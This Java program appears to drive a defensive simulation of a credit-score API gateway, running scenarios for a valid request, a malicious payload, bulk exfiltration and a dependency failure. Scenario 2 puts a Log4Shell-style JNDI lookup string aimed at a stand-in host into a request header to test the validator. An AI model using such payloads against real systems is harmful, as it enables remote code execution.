package com.equifax.simulation;

import com.equifax.simulation.core.AuditLogSingleton;
import com.equifax.simulation.core.CircuitBreaker;
import com.equifax.simulation.core.EventBus;
import com.equifax.simulation.core.SecurityPolicyFactory;
import com.equifax.simulation.gateway.ApiGatewayProxy;
import com.equifax.simulation.models.GatewayResponse;
import com.equifax.simulation.models.RequestContext;
import com.equifax.simulation.observers.AlertObserver;
import com.equifax.simulation.observers.AuditObserver;
import com.equifax.simulation.repositories.MockCreditRepository;
import com.equifax.simulation.services.AuthService;
import com.equifax.simulation.services.CreditScoreService;
import com.equifax.simulation.services.RequestValidator;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

public class Main {
    public static void main(String[] args) {
        EventBus eventBus = new EventBus();
        AuditLogSingleton auditLog = AuditLogSingleton.getInstance();
        AlertObserver alertObserver = new AlertObserver();
        AuditObserver auditObserver = new AuditObserver(auditLog);

        eventBus.subscribe("security.alert", alertObserver::onEvent);
        eventBus.subscribe("audit.event", auditObserver::onEvent);

        CircuitBreaker breaker = new CircuitBreaker(2, 4_000L);
        CreditScoreService scoreService = new CreditScoreService(new MockCreditRepository(), breaker);
        AuthService authService = new AuthService();
        RequestValidator validator = new RequestValidator(SecurityPolicyFactory.createPayloadRules());
        ApiGatewayProxy gateway = new ApiGatewayProxy(authService, validator, scoreService, eventBus);

        System.out.println("=== Simulacao Equifax 2026 (Java) ===");
        System.out.println("Cenario 1: consulta valida");
        GatewayResponse cenario1 = gateway.handleRequest(new RequestContext(
                "token-client-1",
                "10.0.10.11",
                "/credit-score",
                Map.of("user-agent", "trusted-client"),
                Map.of("documentToken", "doc_tok_001")
        ));
        System.out.println(cenario1);

        System.out.println();
        System.out.println("Cenario 2: payload malicioso");
        GatewayResponse cenario2 = gateway.handleRequest(new RequestContext(
                "token-admin-1",
                "10.0.30.77",
                "/credit-score",
                Map.of("exploit", "${jndi:ldap://evil}"),
                Map.of("documentToken", "doc_tok_002")
        ));
        System.out.println(cenario2);

        System.out.println();
        System.out.println("Cenario 3: tentativa de exfiltracao");
        String bulkIp = "10.0.20.99";
        for (int i = 0; i < 4; i++) {
            GatewayResponse response = gateway.handleRequest(new RequestContext(
                    "token-client-1",
                    bulkIp,
                    "/credit-score",
                    Map.of("trace", "bulk-" + i),
                    Map.of("documentToken", "doc_tok_002")
            ));
            System.out.println("bulk #" + (i + 1) + " " + response);
        }

        System.out.println();
        System.out.println("Cenario 4: dependencia indisponivel + circuit breaker");
        RequestContext depFailureReq = new RequestContext(
                "token-soc-1",
                "10.0.40.5",
                "/credit-score",
                Map.of("trace", "soc-check"),
                new LinkedHashMap<>(Map.of(
                        "documentToken", "doc_tok_003",
                        "simulateDependencyFailure", true
                ))
        );
        System.out.println(gateway.handleRequest(depFailureReq));
        System.out.println(gateway.handleRequest(depFailureReq));
        System.out.println(gateway.handleRequest(depFailureReq));

        List<Map<String, Object>> logs = auditLog.all();
        System.out.println();
        System.out.println("Resumo final");
        System.out.println("Total de eventos de auditoria: " + logs.size());
        System.out.println("Total de alertas: " + alertObserver.all().size());
        System.out.println("Ultimos 5 eventos de auditoria:");
        int from = Math.max(0, logs.size() - 5);
        System.out.println(logs.subList(from, logs.size()));
    }
}

